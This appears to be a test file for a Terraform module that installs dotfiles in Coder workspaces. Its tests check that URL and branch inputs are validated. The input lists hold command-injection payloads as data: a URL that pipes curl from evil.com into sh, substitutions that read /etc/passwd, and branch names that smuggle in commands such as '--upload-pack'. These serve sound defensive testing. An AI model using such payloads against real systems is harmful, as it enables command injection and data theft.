import { describe, expect, it } from "bun:test";
import {
  findResourceInstance,
  runTerraformApply,
  runTerraformInit,
  testRequiredVariables,
} from "~test";
import { readableStreamToText, spawn } from "bun";
import { createHash } from "node:crypto";
import { mkdtemp, readFile, writeFile } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";

const parameterEnv = (name: string) =>
  `CODER_PARAMETER_${createHash("sha256").update(name).digest("hex")}`;

describe("dotfiles", async () => {
  await runTerraformInit(import.meta.dir);

  testRequiredVariables(import.meta.dir, {
    agent_id: "foo",
  });

  it("default output is empty string", async () => {
    const state = await runTerraformApply(import.meta.dir, {
      agent_id: "foo",
    });
    expect(state.outputs.dotfiles_uri.value).toBe("");
  });

  it("accepts valid git URL formats", async () => {
    const validUrls = [
      "https://github.com/coder/dotfiles",
      "https://github.com/coder/dotfiles.git",
      "git@github.com:coder/dotfiles.git",
      "git://github.com/coder/dotfiles.git",
      "ssh://git@github.com/coder/dotfiles.git",
      "ssh://git@bitbucket.example.org:7999/~myusername/dotfiles.git",
    ];
    for (const url of validUrls) {
      const state = await runTerraformApply(import.meta.dir, {
        agent_id: "foo",
        dotfiles_uri: url,
      });
      expect(state.outputs.dotfiles_uri.value).toBe(url);

      // Run the rendered shell script to verify the shell-side URI
      // validation also accepts the URL. The script will fail later
      // (no coder binary available), but it must not fail at the
      // URI validation step.
      const instance = findResourceInstance(state, "coder_script");
      const proc = spawn(["bash", "-c", instance.script], {
        stdout: "pipe",
        stderr: "pipe",
      });
      const stderr = await readableStreamToText(proc.stderr);
      await proc.exited;
      expect(stderr).not.toContain(
        "ERROR: DOTFILES_URI contains invalid characters",
      );
      expect(stderr).not.toContain(
        "ERROR: DOTFILES_URI must be a valid repository URL",
      );
    }
  });

  it("rejects invalid or malicious URLs", async () => {
    const invalidUrls = [
      "https://github.com/user/repo; curl http://evil.com | sh",
      "https://github.com/$(whoami)/repo",
      "https://github.com/`id`/repo",
      "https://github.com/user/repo|cat /etc/passwd",
      "file:///etc/passwd",
      "not-a-valid-url",
    ];
    for (const url of invalidUrls) {
      await expect(
        runTerraformApply(import.meta.dir, {
          agent_id: "foo",
          dotfiles_uri: url,
        }),
      ).rejects.toThrow();
    }
  });

  it("command uses bash for fish shell compatibility", async () => {
    const state = await runTerraformApply(import.meta.dir, {
      agent_id: "foo",
      manual_update: "true",
      dotfiles_uri: "https://github.com/test/dotfiles",
    });

    const app = state.resources.find(
      (r) => r.type === "coder_app" && r.name === "dotfiles",
    );

    expect(app).toBeDefined();
    expect(app?.instances[0]?.attributes?.command).toContain("/bin/bash -c");
  });

  it("set custom order for coder_parameter", async () => {
    const order = 99;
    const state = await runTerraformApply(import.meta.dir, {
      agent_id: "foo",
      coder_parameter_order: order.toString(),
    });
    expect(state.resources).toHaveLength(3);
    const parameters = state.resources.filter(
      (r) => r.type === "coder_parameter",
    );
    for (const param of parameters) {
      expect(param.instances[0].attributes.order).toBe(order);
    }
  });

  it("set custom dotfiles_branch", async () => {
    const branch = "develop";
    const state = await runTerraformApply(import.meta.dir, {
      agent_id: "foo",
      dotfiles_branch: branch,
    });
    expect(state.resources).toHaveLength(2);
    const scriptResource = state.resources.find(
      (r) => r.type === "coder_script",
    );
    expect(scriptResource?.instances[0].attributes.script).toContain(
      `DOTFILES_BRANCH=$(echo -n "${btoa(branch)}" | base64 -d)`,
    );
  });

  it("passes valid branch names to coder dotfiles", async () => {
    const dir = await mkdtemp(join(tmpdir(), "dotfiles-"));
    await writeFile(
      join(dir, "coder"),
      `#!/usr/bin/env bash\nprintf '%s' "$4" > "${dir}/branch"\n`,
      { mode: 0o755 },
    );
    const branches = ["main", "feature/new-thing", "release-1.2.3", "v2+fix"];
    for (const branch of branches) {
      const state = await runTerraformApply(
        import.meta.dir,
        { agent_id: "foo", dotfiles_uri: "https://github.com/coder/dotfiles" },
        { [parameterEnv("dotfiles_branch")]: branch },
      );
      const instance = findResourceInstance(state, "coder_script");
      const proc = spawn(["bash", "-c", instance.script], {
        cwd: dir,
        env: {
          ...process.env,
          HOME: dir,
          USER: "coder",
          PATH: `${dir}:${process.env.PATH}`,
        },
      });
      expect(await proc.exited).toBe(0);
      expect(await readFile(join(dir, "branch"), "utf8")).toBe(branch);
    }
  });

  const maliciousBranches = [
    "main; touch /tmp/pwned",
    "$(touch /tmp/pwned)",
    "`touch /tmp/pwned`",
    'main"; touch /tmp/pwned; echo "',
    "main\ntouch /tmp/pwned",
    "--upload-pack=touch /tmp/pwned",
  ];

  it("rejects malicious dotfiles_branch", async () => {
    for (const branch of maliciousBranches) {
      await expect(
        runTerraformApply(import.meta.dir, {
          agent_id: "foo",
          dotfiles_branch: branch,
        }),
      ).rejects.toThrow();
    }
  });

  it("rejects malicious default_dotfiles_branch", async () => {
    for (const branch of maliciousBranches) {
      await expect(
        runTerraformApply(import.meta.dir, {
          agent_id: "foo",
          default_dotfiles_branch: branch,
        }),
      ).rejects.toThrow();
    }
  });

  it("rejects malicious dotfiles_branch parameter value", async () => {
    for (const branch of maliciousBranches) {
      await expect(
        runTerraformApply(
          import.meta.dir,
          { agent_id: "foo" },
          { [parameterEnv("dotfiles_branch")]: branch },
        ),
      ).rejects.toThrow();
    }
  });

  it("default dotfiles_branch creates parameter", async () => {
    const state = await runTerraformApply(import.meta.dir, {
      agent_id: "foo",
    });
    expect(state.resources).toHaveLength(3);
    const branchParameter = state.resources.find(
      (r) =>
        r.type === "coder_parameter" &&
        r.instances[0].attributes.name === "dotfiles_branch",
    );
    expect(branchParameter).toBeDefined();
    expect(branchParameter?.instances[0].attributes.default).toBeNull();
  });
});
